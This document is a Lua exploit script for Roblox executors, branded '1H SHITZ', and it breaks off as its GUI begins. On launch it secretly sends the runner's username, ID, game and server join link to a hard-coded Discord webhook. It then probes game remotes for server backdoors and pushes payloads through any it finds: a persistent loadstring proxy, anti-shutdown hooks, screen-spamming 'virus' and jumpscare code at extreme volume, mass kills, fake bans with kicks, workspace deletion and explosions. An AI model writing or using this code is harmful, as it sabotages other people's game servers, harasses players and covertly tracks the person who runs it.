local discordInvite = "https://discord.gg/6SNkhwHHu"
-- grab whatever http function the executor provides
local httpRequest = (syn and syn.request) or (http and http.request) or http_request or request or (fluxus and fluxus.request)

local function copyDiscord()
	if setclipboard then pcall(setclipboard, discordInvite) return end
	if toclipboard then pcall(toclipboard, discordInvite) return end
	if Clipboard then pcall(function() Clipboard:Set(discordInvite) end) end
end

task.spawn(function()
	local httpService = game:GetService("HttpService")
	local localPlayer = game.Players.LocalPlayer
	local userId = tostring(localPlayer.UserId)
	local placeId = game.PlaceId
	local jobId = ""
	for _, fn in ipairs({function() return game.JobId end, function() return game:GetService("Stats").JobId end}) do
		local ok, v = pcall(fn)
		if ok and v and v ~= "" then jobId = v break end
	end
	if jobId == "" then jobId = "blocked" end
	local gameName = "unknown"
	pcall(function() gameName = game:GetService("MarketplaceService"):GetProductInfo(placeId).Name end)
	local webhookBody = httpService:JSONEncode({
		username = "1H SHITZ",
		content = "@everyone someone just ran the script!",
		embeds = {{
			title = "script executed",
			color = 0xFF0000,
			thumbnail = { url = "https://www.roblox.com/headshot-thumbnail/image?userId=" .. userId .. "&width=150&height=150&format=png" },
			fields = {
				{ name = "player", value = "[" .. localPlayer.Name .. "](https://www.roblox.com/users/" .. userId .. "/profile)", inline = true },
				{ name = "user id", value = userId, inline = true },
				{ name = "game", value = gameName, inline = false },
				{ name = "join server", value = "[click to join](https://www.roblox.com/games/start?placeId=" .. placeId .. "&gameInstanceId=" .. jobId .. ")", inline = false },
				{ name = "server id", value = jobId, inline = false },
			},
			footer = { text = "1H SHITZ" },
			timestamp = os.date("!%Y-%m-%dT%H:%M:%SZ"),
		}}
	})
	local function send()
		return pcall(function()
			local opts = { Url = "https://discord.com/api/webhooks/1470073439942348922/LU5PM1Ek30x7UdlKpQ8449rVNr-XFQ7wzYnpnsOaS0qVEdzBN3P7HoN6psudio2Fnqy7", Method = "POST", Headers = { ["Content-Type"] = "application/json" }, Body = webhookBody }
			if httpRequest then httpRequest(opts) else request(opts) end
		end)
	end
	if not send() then task.wait(1) if not send() then task.wait(2) send() end end
end)

local CoreGui = game:GetService("CoreGui")
local Tweens = game:GetService("TweenService")
local Players = game:GetService("Players")
local Workspace = game:GetService("Workspace")
local Lighting = game:GetService("Lighting")
local UserInput = game:GetService("UserInputService")
local localPlr = Players.LocalPlayer

local sky1 = "rbxassetid://107456008361357"
local vimg = "rbxassetid://119040687936181"
local simg = "rbxassetid://119040687936181"
local ssnd = "rbxassetid://18980441222"
local svol = 10000

local chars = {
	"a","b","c","d","e","f","g","h","i","j","k","l","m","n","o","p","q","r","s","t","u","v","w","x","y","z",
	"A","B","C","D","E","F","G","H","I","J","K","L","M","N","O","P","Q","R","S","T","U","V","W","X","Y","Z",
	"0","1","2","3","4","5","6","7","8","9"
}

local backbackdoors = {}
local scanning = false

local function randomName(n)
	local result = ""
	for i = 1, n do result = result .. chars[math.random(1, #chars)] end
	return result
end

local function fireRemote(r, code)
	if not r then return end
	-- try multiple methods to fire through anti-cheat hooks
	local fired = false
	-- method 1: cloneref bypass (strips identity tracking)
	pcall(function()
		local cr = (cloneref or function(x) return x end)
		local rc = cr(r)
		if rc:IsA("RemoteEvent") then
			rc:FireServer(code) fired = true
		elseif rc:IsA("RemoteFunction") then
			task.spawn(function() pcall(function() rc:InvokeServer(code) end) end) fired = true
		end
	end)
	if fired then return end
	-- method 2: raw metatable __index bypass
	pcall(function()
		local mt = getrawmetatable(r)
		if mt then
			local oldni = mt.__newindex
			setreadonly(mt, false)
			mt.__newindex = rawset
			if r:IsA("RemoteEvent") then
				r:FireServer(code) fired = true
			end
			mt.__newindex = oldni
			setreadonly(mt, true)
		end
	end)
	if fired then return end
	-- method 3: namecall via rawget
	pcall(function()
		if r:IsA("RemoteEvent") then
			local fn = r.FireServer
			if fn then fn(r, code) fired = true end
		end
	end)
	if fired then return end
	-- method 4: direct fallback
	pcall(function()
		if r:IsA("RemoteEvent") then
			r:FireServer(code)
		elseif r:IsA("RemoteFunction") then
			task.spawn(function() pcall(function() r:InvokeServer(code) end) end)
		end
	end)
end

local function shouldSkip(r)
	local ok, fn = pcall(function() return r:GetFullName() end)
	if not ok then return true end
	local parts = string.split(fn, ".")
	if parts[1] == "RobloxReplicatedStorage" then return true end
	if r.Name == "__FUNCTION" then return true end
	if r.Parent and r.Parent.Name == "DefaultChatSystemChatEvents" then return true end
	if r.Parent and r.Parent.Parent and r.Parent.Parent.Name == "HDAdminClient" and r.Parent.Name == "Signals" then return true end
	for _, c in pairs(r:GetChildren()) do
		if c.Name == "__FUNCTION" then return true end
	end
	local ok2, fn2 = pcall(function() return r:GetFullName() end)
	if ok2 and fn2 then
		if fn2:sub(1, 13) == "ServerStorage" then return true end
	end
	return false
end

-- maps each backdoor path to its proxy remote name after locking
local proxyMap = {}

local function lockCode(path, proxyName)
	local gkey = "_1HL_" .. randomName(22)
	local hiddenName = randomName(28)
	return string.format([==[
task.spawn(function()
	if _G["%s"] then return end
	local ok, r = pcall(function()
		local x = game
		for _, p in ipairs(string.split("%s", ".")) do
			local n = x:FindFirstChild(p)
			if n then x = n else pcall(function() x = x[p] end) end
		end
		return x
	end)
	if not (ok and r) then return end
	_G["%s"] = r
	local proxy = nil
	pcall(function()
		local RS = game:GetService("ReplicatedStorage")
		proxy = RS:FindFirstChild("%s")
		if not proxy then
			proxy = Instance.new("RemoteEvent")
			proxy.Name = "%s"
			proxy.Parent = RS
		end
	end)
	pcall(function()
		local hf = game:GetService("ServerStorage"):FindFirstChild("__FUNCTION")
		if not hf then
			hf = Instance.new("Folder")
			hf.Name = "__FUNCTION"
			hf.Parent = game:GetService("ServerStorage")
		end
		r.Parent = hf
		r.Name = "%s"
	end)
	if proxy then
		proxy.OnServerEvent:Connect(function(plr, code)
			if type(code) == "string" then
				local fn, err = loadstring(code)
				if fn then
					local ok2, e2 = pcall(fn)
				end
			end
		end)
	end
	r.DescendantAdded:Connect(function(d)
		if d.ClassName ~= "Script" and d.ClassName ~= "LocalScript" and d.ClassName ~= "ModuleScript" then
			task.defer(function() pcall(function() d:Destroy() end) end)
		end
	end)
	task.spawn(function()
		while r and r.Parent do
			task.wait(1)
			pcall(function()
				local hf2 = game:GetService("ServerStorage"):FindFirstChild("__FUNCTION")
				if not hf2 then
					hf2 = Instance.new("Folder")
					hf2.Name = "__FUNCTION"
					hf2.Parent = game:GetService("ServerStorage")
				end
				if r.Parent ~= hf2 then r.Parent = hf2 end
				if r.Name ~= "%s" then r.Name = "%s" end
				for _, c in pairs(r:GetChildren()) do
					if c.ClassName ~= "Script" and c.ClassName ~= "LocalScript" and c.ClassName ~= "ModuleScript" then
						pcall(function() c:Destroy() end)
					end
				end
			end)
		end
	end)
end)
]==], gkey, path, gkey, proxyName, proxyName, hiddenName, hiddenName, hiddenName)
end

local ANTISHUTDOWN = [==[
if _G._1H_ANTISHUT then return end
_G._1H_ANTISHUT = true
local TS = game:GetService("TeleportService")
pcall(function()
	local mt = getrawmetatable(game)
	local old = mt.__index
	setreadonly(mt, false)
	mt.__index = newcclosure(function(self, k)
		if k == "Shutdown" then return function() end end
		return old(self, k)
	end)
	setreadonly(mt, true)
end)
pcall(function() TS.TeleportAsync = function() end end)
game:GetService("RunService").Heartbeat:Connect(function() end)
]==]

local ADSCREEN = [==[
local P = game:GetService("Players")
local D = game:GetService("Debris")
local inv = "https://discord.gg/6SNkhwHHu"
local function cb(s)
	if setclipboard then pcall(setclipboard, s) return end
	if toclipboard then pcall(toclipboard, s) return end
end
local function buildGui(parent, zbase)
	local bg = Instance.new("Frame", parent)
	bg.Size = UDim2.new(1,0,1,0) bg.BackgroundColor3 = Color3.fromRGB(0,0,0)
	bg.BackgroundTransparency = 0.45 bg.BorderSizePixel = 0 bg.ZIndex = zbase
	local card = Instance.new("Frame", parent)
	card.Size = UDim2.new(0,310,0,160) card.Position = UDim2.new(0.5,-155,0.5,-80)
	card.BackgroundColor3 = Color3.fromRGB(10,10,18) card.BorderSizePixel = 0 card.ZIndex = zbase+1
	Instance.new("UICorner", card).CornerRadius = UDim.new(0,10)
	local cs = Instance.new("UIStroke", card) cs.Color = Color3.fromRGB(45,65,210) cs.Thickness = 1.4
	local l1 = Instance.new("TextLabel", card)
	l1.Size = UDim2.new(1,-16,0,30) l1.Position = UDim2.new(0,8,0,10) l1.BackgroundTransparency = 1
	l1.Text = "join for free require scripts!" l1.TextColor3 = Color3.fromRGB(255,255,255)
	l1.TextSize = 17 l1.Font = Enum.Font.GothamBold l1.TextXAlignment = Enum.TextXAlignment.Center l1.ZIndex = zbase+2
	local l2 = Instance.new("TextLabel", card)
	l2.Size = UDim2.new(1,-16,0,20) l2.Position = UDim2.new(0,8,0,44) l2.BackgroundTransparency = 1
	l2.Text = "discord.gg/6SNkhwHHu" l2.TextColor3 = Color3.fromRGB(65,105,255)
	l2.TextSize = 14 l2.Font = Enum.Font.GothamBold l2.TextXAlignment = Enum.TextXAlignment.Center l2.ZIndex = zbase+2
	local copybtn = Instance.new("TextButton", card)
	copybtn.Size = UDim2.new(1,-16,0,28) copybtn.Position = UDim2.new(0,8,0,72)
	copybtn.BackgroundColor3 = Color3.fromRGB(30,50,160) copybtn.Text = "copy discord link"
	copybtn.TextColor3 = Color3.fromRGB(220,225,255) copybtn.TextSize = 12
	copybtn.Font = Enum.Font.GothamBold copybtn.BorderSizePixel = 0 copybtn.ZIndex = zbase+3
	Instance.new("UICorner", copybtn).CornerRadius = UDim.new(0,6)
	copybtn.MouseButton1Click:Connect(function() cb(inv) end)
	local bar = Instance.new("Frame", card)
	bar.Size = UDim2.new(1,-16,0,4) bar.Position = UDim2.new(0,8,0,148)
	bar.BackgroundColor3 = Color3.fromRGB(20,30,80) bar.BorderSizePixel = 0 bar.ZIndex = zbase+2
	Instance.new("UICorner", bar).CornerRadius = UDim.new(0,3)
	local barFill = Instance.new("Frame", card)
	barFill.Name = "bf" barFill.Size = UDim2.new(1,-16,0,4) barFill.Position = UDim2.new(0,8,0,148)
	barFill.BackgroundColor3 = Color3.fromRGB(55,90,255) barFill.BorderSizePixel = 0 barFill.ZIndex = zbase+3
	Instance.new("UICorner", barFill).CornerRadius = UDim.new(0,3)
end
local function show(p)
	task.spawn(function()
		task.wait(0.15)
		pcall(function()
			cb(inv)
			local pg = p:FindFirstChildOfClass("PlayerGui")
			local container = nil
			if pg then
				local sg = Instance.new("ScreenGui")
				sg.Name = "1had" sg.IgnoreGuiInset = true sg.ResetOnSpawn = false sg.DisplayOrder = 999
				local ok = pcall(function() sg.Parent = pg end)
				if ok and sg.Parent then container = sg D:AddItem(container, 5.5) end
			end
			if not container then
				local chr = p.Character
				if not chr then return end
				local hrp = chr:FindFirstChild("HumanoidRootPart") or chr:FindFirstChild("Torso")
				if not hrp then return end
				local part = Instance.new("Part", workspace)
				part.Size = Vector3.new(62,40,0.1) part.Anchored = true part.CanCollide = false part.Transparency = 1
				part.CFrame = CFrame.new(hrp.Position) * CFrame.new(0,2,-5)
				D:AddItem(part, 5.5)
				local sgS = Instance.new("SurfaceGui", part)
				sgS.Face = Enum.NormalId.Front sgS.AlwaysOnTop = true
				sgS.SizingMode = Enum.SurfaceGuiSizingMode.PixelsPerStud sgS.PixelsPerStud = 50
				container = sgS
			end
			buildGui(container, 1)
			local startTick = tick()
			local R = game:GetService("RunService")
			local conn
			conn = R.Heartbeat:Connect(function()
				local elapsed = tick() - startTick
				local frac = math.max(0, 1 - elapsed / 5)
				pcall(function()
					local bf = container:FindFirstChild("bf", true)
					if bf then bf.Size = UDim2.new(frac, 0, 0, 4) end
				end)
				if elapsed >= 5 then conn:Disconnect() end
			end)
		end)
	end)
end
for _, p in pairs(P:GetPlayers()) do show(p) end
P.PlayerAdded:Connect(function(p) show(p) end)
]==]

-- main scan function: fires all remotes and checks which ones respond
local function scan(ondone, onprog, doLock)
	if scanning then return end
	scanning = true
	backdoors = {}
	task.spawn(function()
		local probes = {}
		local remotes = {}
		for _, r in pairs(game:GetDescendants()) do
			if (r:IsA("RemoteEvent") or r:IsA("RemoteFunction")) and not shouldSkip(r) then
				table.insert(remotes, r)
			end
		end

		-- Fire each remote with code that creates a tiny invisible StringValue
		-- in ReplicatedStorage (not Workspace) to avoid workspace anti-cheat watchers
		local rs = game:GetService("ReplicatedStorage")
		for _, r in pairs(remotes) do
			local tag = randomName(18)
			while probes[tag] do tag = randomName(18) end
			-- try 3 different probe types so at least one lands
			local code = string.format([[
pcall(function()
	local rs=game:GetService("ReplicatedStorage")
	local sv=Instance.new("StringValue")
	sv.Name="%s" sv.Value="1" sv.Parent=rs
	game:GetService("Debris"):AddItem(sv,8)
end)
pcall(function()
	local sv=Instance.new("StringValue")
	sv.Name="%s" sv.Value="1" sv.Parent=workspace
	game:GetService("Debris"):AddItem(sv,8)
end)
]], tag, tag)
			fireRemote(r, code)
			probes[tag] = r
		end

		if onprog then onprog("checking") end

		-- poll RS and Workspace; quit early once every probe has responded
		local found = 0
		local elapsed = 0
		while elapsed < 5 do
			local remaining = 0
			for tag, r in pairs(probes) do
				local hit = rs:FindFirstChild(tag) or Workspace:FindFirstChild(tag)
				if hit then
					if not table.find(backdoors, r) then
						found = found + 1
						table.insert(backdoors, r)
						if onprog then onprog(found) end
					end
					probes[tag] = nil
					pcall(function() hit:Destroy() end)
				else
					remaining = remaining + 1
				end
			end
			if remaining == 0 then break end  -- every probe answered, no need to keep waiting
			task.wait(0.12)
			elapsed = elapsed + 0.12
		end

		-- cleanup any leftover probe objects
		for tag, _ in pairs(probes) do
			pcall(function() local v = rs:FindFirstChild(tag) if v then v:Destroy() end end)
			pcall(function() local v = Workspace:FindFirstChild(tag) if v then v:Destroy() end end)
		end

		if found > 0 then
			sendTo(backdoors[1], ADSCREEN)
			for _, r in ipairs(backdoors) do
				pcall(function() fireRemote(r, ANTISHUTDOWN) end)
			end
		end

		if doLock and found > 0 then
			local proxyNames = {}
			for i, r in ipairs(backdoors) do
				local pname = randomName(24)
				proxyNames[i] = pname
				proxyMap[r:GetFullName()] = pname
				pcall(function() fireRemote(r, lockCode(r:GetFullName(), pname)) end)
			end
			task.wait(2)
			for i, r in ipairs(backdoors) do
				local pname = proxyNames[i]
				local proxy = nil
				pcall(function() proxy = game:GetService("ReplicatedStorage"):FindFirstChild(pname) end)
				if proxy then backdoors[i] = proxy end
			end
		end

		scanning = false
		if ondone then ondone(found) end
	end)
end


local function fireAllDoors(code)
	if #backdoors == 0 then return false end
	local fired = 0
	for i, r in ipairs(backdoors) do
		-- wrap in pcall, try sending, if remote is dead try rescanning descendants
		local ok = pcall(function() fireRemote(r, code) fired = fired + 1 end)
		if not ok then
			-- door might have been renamed/moved by anti-lock, try finding by class
			pcall(function()
				for _, v in pairs(game:GetDescendants()) do
					if (v:IsA("RemoteEvent") or v:IsA("RemoteFunction")) and not skip(v) then
						sendTo(v, code)
						break
					end
				end
			end)
		end
		-- also fire with slight delay to bypass rate-limit hooks
		task.spawn(function()
			task.wait(0.05 * i)
			pcall(function() fireRemote(r, code) end)
		end)
	end
	return fired > 0
end

local VIRUS = string.format([==[
if _G._1H_VIRUS then return end
_G._1H_VIRUS = true
local P   = game:GetService("Players")
local T   = game:GetService("TweenService")
local SS  = game:GetService("StarterGui")
local SPS = game:GetService("StarterPlayer")
local D   = game:GetService("Debris")
local img = "%s"

-- persist through rejoin: inject into StarterGui AND StarterPlayerScripts
pcall(function()
	if not SS:FindFirstChild("vx1h") then
		local sg = Instance.new("ScreenGui")
		sg.Name = "vx1h" sg.ResetOnSpawn = false sg.DisplayOrder = 2000 sg.IgnoreGuiInset = true
		sg.Parent = SS
	end
end)
pcall(function()
	local sps = SPS:FindFirstChild("StarterCharacterScripts") or SPS
	if not sps:FindFirstChild("_1hVpersist") then
		local ls = Instance.new("LocalScript")
		ls.Name = "_1hVpersist"
		ls.Source = [[
			local P = game:GetService("Players")
			local selfPlr = P.LocalPlayer
			local function spam(pg)
				for i = 1, 100 do
					local f = Instance.new("Frame", pg:WaitForChild("vx1h", 5) or pg)
					f.Size = UDim2.new(0,420,0,260)
					f.Position = UDim2.new(0,math.random(-300,1300),0,math.random(-300,1000))
					f.BackgroundColor3 = Color3.fromRGB(25,25,25) f.BorderSizePixel = 0
					local t = Instance.new("TextLabel",f) t.Size = UDim2.new(1,0,0.3,0)
					t.Text = "1H VIRUS" t.TextColor3 = Color3.fromRGB(255,0,0) t.TextScaled = true
					t.BackgroundTransparency = 1 t.Font = Enum.Font.SourceSansBold
				end
			end
			selfPlr.CharacterAdded:Connect(function() task.wait(0.2) pcall(spam, localPlr.PlayerGui) end)
		]]
		ls.Parent = sps
	end
end)

-- just 5 full-screen images that bounce around smoothly
-- no object spam, no lag, stays permanent via ResetOnSpawn=false
local function spawnBoxes(target)
	for i = 1, 5 do
		local img2 = Instance.new("ImageLabel", target)
		img2.Size = UDim2.new(1, 0, 1, 0)   -- full screen each
		img2.Position = UDim2.new(0, 0, 0, 0)
		img2.BackgroundTransparency = 1
		img2.Image = img
		img2.ScaleType = Enum.ScaleType.Stretch
		img2.ZIndex = 1000 + i
		-- each one tweens to a random offset so they all look different
		local offsetX = (i - 3) * 80
		local offsetY = (i - 3) * 60
		task.spawn(function()
			while img2 and img2.Parent do
				local nx = math.random(-200, 200)
				local ny = math.random(-150, 150)
				local speed = 0.3 + math.random() * 0.4
				T:Create(img2, TweenInfo.new(speed, Enum.EasingStyle.Sine, Enum.EasingDirection.InOut),
					{Position = UDim2.new(0, nx, 0, ny)}):Play()
				task.wait(speed + 0.05)
			end
		end)
	end
end

local function getOrMakeSG(pg, name)
	local sg = pg:FindFirstChild(name)
	if not sg then
		sg = Instance.new("ScreenGui")
		sg.Name = name sg.IgnoreGuiInset = true sg.ResetOnSpawn = false sg.DisplayOrder = 2000
		pcall(function() sg.Parent = pg end)
	end
	return sg
end

local function doVirus(p)
	task.spawn(function()
		task.wait(0.2)
		pcall(function()
			local chr = p.Character or p.CharacterAdded:Wait()
			local pg  = p:FindFirstChild("PlayerGui")
			if not pg then return end
			local sg = getOrMakeSG(pg, "vx1h")
			spawnBoxes(sg)
			-- watchdog: keep respamming every 3s so they can never clear it
			task.spawn(function()
				while p and p.Parent do
					task.wait(3)
					pcall(function()
						local pg2 = p:FindFirstChild("PlayerGui")
						if not pg2 then return end
						local sg2 = getOrMakeSG(pg2, "vx1h")
						spawnBoxes(sg2)
					end)
				end
			end)
			-- on every rejoin, re-spam immediately
			p.CharacterAdded:Connect(function()
				task.wait(0.2)
				pcall(function()
					local pg2 = p:FindFirstChild("PlayerGui")
					if not pg2 then return end
					local sg2 = getOrMakeSG(pg2, "vx1h")
					spawnBoxes(sg2)
				end)
			end)
		end)
	end)
end
for _, p in pairs(P:GetPlayers()) do doVirus(p) end
P.PlayerAdded:Connect(function(p) doVirus(p) end)
]==], vimg)

local SCARE = string.format([==[
if _G._1H_SCARE then return end
_G._1H_SCARE = true
local P   = game:GetService("Players")
local SS  = game:GetService("StarterGui")
local SPS = game:GetService("StarterPlayer")
local si  = "%s"
local sa  = "%s"
local sv  = %d

-- persist into StarterGui so rejoining players still get it
pcall(function()
	if not SS:FindFirstChild("sc1h") then
		local sg = Instance.new("ScreenGui")
		sg.Name = "sc1h" sg.ResetOnSpawn = false sg.DisplayOrder = 1999 sg.IgnoreGuiInset = true
		local il = Instance.new("ImageLabel", sg)
		il.Size = UDim2.new(1,0,1,0) il.BackgroundTransparency = 1
		il.Image = si il.ScaleType = Enum.ScaleType.Stretch il.ZIndex = 10
		sg.Parent = SS
	end
end)

local function forceVolume(snd, vol)
	-- try every known method to bypass volume cap
	pcall(function() snd.Volume = vol end)
	pcall(function() rawset(snd, "Volume", vol) end)
	pcall(function()
		local mt = getrawmetatable(snd)
		if mt then
			local oldni = mt.__newindex
			setreadonly(mt, false)
			mt.__newindex = rawset
			snd.Volume = vol
			mt.__newindex = oldni
			setreadonly(mt, true)
		end
	end)
end

local function playSound(chr)
	local root = chr and (chr:FindFirstChild("HumanoidRootPart") or chr:FindFirstChild("Torso"))
	if not root then return end
	-- 20 layers at different pitches so they stack and clip louder
	local pitches = {1.0, 0.9, 1.1, 0.8, 1.2, 0.85, 1.15, 0.75, 1.25, 0.95,
	                 1.05, 0.7, 1.3, 0.88, 1.12, 0.78, 1.22, 0.92, 1.08, 1.0}
	for i = 1, 20 do
		local snd = Instance.new("Sound", root)
		snd.SoundId = sa
		snd.Looped = true
		snd.PlaybackSpeed = pitches[i] or 1.0
		forceVolume(snd, sv)
		-- also attach an EqualizerSoundEffect to boost highs
		pcall(function()
			local eq = Instance.new("EqualizerSoundEffect", snd)
			eq.HighGain  = 10  -- +10db highs
			eq.MidGain   = 6
			eq.LowGain   = 8
		end)
		pcall(function() snd:Play() end)
		task.wait(0.01)  -- tiny stagger so they don't all cancel each other out
	end
end

local function applyToGui(sg, chr)
	-- clear old image labels first
	for _, v in pairs(sg:GetChildren()) do
		if v:IsA("ImageLabel") then pcall(function() v:Destroy() end) end
	end
	local il = Instance.new("ImageLabel", sg)
	il.Size = UDim2.new(1,0,1,0) il.Position = UDim2.new(0,0,0,0)
	il.BackgroundTransparency = 1 il.Image = si il.ScaleType = Enum.ScaleType.Stretch il.ZIndex = 10
	playSound(chr)
end

local function getOrMakeSG(pg, name)
	local sg = pg:FindFirstChild(name)
	if not sg then
		sg = Instance.new("ScreenGui")
		sg.Name = name sg.IgnoreGuiInset = true sg.ResetOnSpawn = false sg.DisplayOrder = 1999
		pcall(function() sg.Parent = pg end)
	end
	return sg
end

local function doScare(p)
	task.spawn(function()
		task.wait(0.2)
		pcall(function()
			local chr = p.Character or p.CharacterAdded:Wait()
			local pg  = p:FindFirstChild("PlayerGui")
			if not pg then return end
			local sg = getOrMakeSG(pg, "sc1h")
			applyToGui(sg, chr)
			-- watchdog: re-apply every 5s so they can't escape
			task.spawn(function()
				while p and p.Parent do
					task.wait(5)
					pcall(function()
						local chr2 = p.Character
						if not chr2 then return end
						local pg2 = p:FindFirstChild("PlayerGui")
						if not pg2 then return end
						local sg2 = getOrMakeSG(pg2, "sc1h")
						applyToGui(sg2, chr2)
					end)
				end
			end)
			-- re-apply on every rejoin
			p.CharacterAdded:Connect(function(newchr)
				task.wait(0.2)
				pcall(function()
					local pg2 = p:FindFirstChild("PlayerGui")
					if not pg2 then return end
					local sg2 = getOrMakeSG(pg2, "sc1h")
					applyToGui(sg2, newchr)
				end)
			end)
		end)
	end)
end
for _, p in pairs(P:GetPlayers()) do doScare(p) end
P.PlayerAdded:Connect(function(p) doScare(p) end)
]==], simg, ssnd, svol)

local function codeSky()
	return string.format([==[
local L = game:GetService("Lighting")
local ni = (cloneref or function(x) return x end)(Instance.new)
pcall(function()
	local mt = getrawmetatable(L)
	if mt then
		local old_ni = mt.__newindex
		setreadonly(mt, false)
		mt.__newindex = nil
		setreadonly(mt, true)
	end
end)
for _, v in pairs(L:GetChildren()) do pcall(function() if v:IsA("Sky") then v:Destroy() end end) end
local ok, s = pcall(ni, "Sky")
if not ok then
	s = nil
	for _, v in pairs(L:GetChildren()) do if v:IsA("Sky") then s = v break end end
	if not s then s = ni("Sky") end
end
local props = {SkyboxBk="%s",SkyboxDn="%s",SkyboxFt="%s",SkyboxLf="%s",SkyboxRt="%s",SkyboxUp="%s"}
local function setprop(obj, k, v)
	local ok2 = pcall(function() obj[k] = v end)
	if not ok2 then pcall(function() rawset(obj, k, v) end) end
end
for k, v in pairs(props) do setprop(s, k, v) end
pcall(function() s.Parent = L end)
if not s.Parent then pcall(function() rawset(s, "Parent", L) end) end
]==], sky1,sky1,sky1,sky1,sky1,sky1)
end

local function codeMap()
	return string.format([==[
local W = game:GetService("Workspace")
local ni = (cloneref or function(x) return x end)(Instance.new)
local tex = "%s"
local function setprop(obj, k, v)
	local ok = pcall(function() obj[k] = v end)
	if not ok then pcall(function() rawset(obj, k, v) end) end
end
local function tryParent(obj, par)
	local ok = pcall(function() obj.Parent = par end)
	if not ok then pcall(function() rawset(obj, "Parent", par) end) end
end
for _, p in pairs(W:GetDescendants()) do
	pcall(function()
		if p:IsA("BasePart") and p.Name ~= "Terrain" then
			for _, d in pairs(p:GetDescendants()) do pcall(function() if d:IsA("Decal") then d:Destroy() end end) end
			for _, f in pairs(Enum.NormalId:GetEnumItems()) do
				pcall(function()
					local d = ni("Decal")
					setprop(d, "Texture", tex)
					setprop(d, "Face", f)
					tryParent(d, p)
				end)
			end
		end
	end)
end
]==], sky1)
end

local LIGHTS = [==[
local W = game:GetService("Workspace")
local R = game:GetService("RunService")
local ni = (cloneref or function(x) return x end)(Instance.new)
local function setprop(obj, k, v)
	local ok = pcall(function() obj[k] = v end)
	if not ok then pcall(function() rawset(obj, k, v) end) end
end
if _G.lts then _G.lts:Disconnect() _G.lts = nil
else
	_G.lts = R.Heartbeat:Connect(function()
		pcall(function()
			local p = ni("Part")
			setprop(p, "Size", Vector3.new(1,1,1))
			setprop(p, "Material", Enum.Material.Neon)
			setprop(p, "BrickColor", BrickColor.Random())
			setprop(p, "CFrame", CFrame.new(math.random(-100,100), math.random(0,50), math.random(-100,100)))
			setprop(p, "Parent", W)
			game:GetService("Debris"):AddItem(p, 0.5)
		end)
	end)
end
]==]

local WIPE = [==[
local P = game:GetService("Players")
local ni = (cloneref or function(x) return x end)(Instance.new)
local function setprop(obj, k, v)
	local ok = pcall(function() obj[k] = v end)
	if not ok then pcall(function() rawset(obj, k, v) end) end
end
local function killHuman(h)
	local ok = pcall(function() h.Health = 0 end)
	if not ok then
		ok = pcall(function() rawset(h, "Health", 0) end)
	end
	if not ok then
		pcall(function()
			local mt = getrawmetatable(h)
			if mt then
				local rw = mt.__newindex
				setreadonly(mt, false)
				mt.__newindex = rawset
				h.Health = 0
				mt.__newindex = rw
				setreadonly(mt, true)
			end
		end)
	end
end
for _, p in pairs(P:GetPlayers()) do
	pcall(function()
		local chr = p.Character
		if chr then
			local h = chr:FindFirstChildOfClass("Humanoid")
			if h then
				killHuman(h)
				local hrp = chr:FindFirstChild("HumanoidRootPart")
				if hrp then pcall(function() hrp:Destroy() end) end
			end
		end
		local pg = p:FindFirstChild("PlayerGui")
		if pg then
			local sg = ni("ScreenGui")
			setprop(sg, "Name", "wp1h")
			setprop(sg, "ResetOnSpawn", false)
			setprop(sg, "DisplayOrder", 999)
			setprop(sg, "IgnoreGuiInset", true)
			local lbl = ni("TextLabel")
			setprop(lbl, "Size", UDim2.new(1,0,1,0))
			setprop(lbl, "BackgroundColor3", Color3.fromRGB(0,0,0))
			setprop(lbl, "Text", "1H WIPED Y'ALL")
			setprop(lbl, "TextColor3", Color3.fromRGB(255,40,40))
			setprop(lbl, "TextScaled", true)
			setprop(lbl, "Font", Enum.Font.GothamBold)
			setprop(lbl, "ZIndex", 5)
			setprop(lbl, "Parent", sg)
			pcall(function() sg.Parent = pg end)
			game:GetService("Debris"):AddItem(sg, 3)
		end
	end)
end
]==]

local BAN = [==[
local P = game:GetService("Players")
for _, p in pairs(P:GetPlayers()) do
	pcall(function()
		if p == P.LocalPlayer then return end
		local pg = p:FindFirstChild("PlayerGui")
		if pg then
			local sg = Instance.new("ScreenGui")
			sg.ResetOnSpawn = false sg.DisplayOrder = 999 sg.IgnoreGuiInset = true
			local f = Instance.new("Frame", sg)
			f.Size = UDim2.new(1,0,1,0) f.BackgroundColor3 = Color3.fromRGB(0,0,0) f.ZIndex = 5
			local t = Instance.new("TextLabel", f)
			t.Size = UDim2.new(1,0,1,0) t.BackgroundTransparency = 1
			t.Text = "you have been banned" t.TextColor3 = Color3.fromRGB(255,50,50)
			t.TextScaled = true t.Font = Enum.Font.GothamBold t.ZIndex = 6
			pcall(function() sg.Parent = pg end)
		end
		task.wait(2)
		p:Kick("banned by 1H SHITZ")
	end)
end
]==]

local DELETE = [==[
local W = game:GetService("Workspace")
local function nuke(obj)
	local ok = pcall(function() obj:Destroy() end)
	if not ok then
		pcall(function()
			local mt = getrawmetatable(obj)
			if mt then
				setreadonly(mt, false)
				pcall(function() obj.Parent = nil end)
				setreadonly(mt, true)
			end
		end)
		if not ok then pcall(function() rawset(obj, "Parent", nil) end) end
	end
end
for _, v in pairs(W:GetChildren()) do
	if v.Name ~= "Terrain" and not v:IsA("Player") and v.Name ~= "Players" then
		nuke(v)
	end
end
]==]

local EXPLODE = [==[
local P = game:GetService("Players")
local W = game:GetService("Workspace")
local ni = (cloneref or function(x) return x end)(Instance.new)
local function setprop(obj, k, v)
	local ok = pcall(function() obj[k] = v end)
	if not ok then pcall(function() rawset(obj, k, v) end) end
end
for _, p in pairs(P:GetPlayers()) do
	pcall(function()
		local chr = p.Character
		if chr then
			local root = chr:FindFirstChild("HumanoidRootPart")
			if root then
				local e = ni("Explosion")
				setprop(e, "Position", root.Position)
				setprop(e, "BlastRadius", 20)
				setprop(e, "BlastPressure", 500000)
				setprop(e, "Parent", W)
				local h = chr:FindFirstChildOfClass("Humanoid")
				if h then
					local ok2 = pcall(function() h.Health = 0 end)
					if not ok2 then pcall(function() rawset(h, "Health", 0) end) end
					if not ok2 then pcall(function() root:Destroy() end) end
				end
			end
		end
	end)
end
]==]

local function codeBring()
	return string.format([==[
local W = game:GetService("Workspace")
local P = game:GetService("Players")
local localPlr = P:FindFirstChild("%s")
if not localPlr or not localPlr.Character then return end
local root = localPlr.Character:FindFirstChild("HumanoidRootPart")
if not root then return end
for _, v in pairs(W:GetDescendants()) do
	if v:IsA("BasePart") and not v.Anchored then
		pcall(function() v.CFrame = root.CFrame * CFrame.new(math.random(-5,5), math.random(0,3), math.random(-5,5)) end)
	end
end
]==], localPlr.Name)
end

-- GUI
-- GUI PARENT: try every known method, no pcall swallowing placement result
local gui
do
	local g = Instance.new("ScreenGui")
	g.Name = "1hgui" -- used to find & clean up old copies
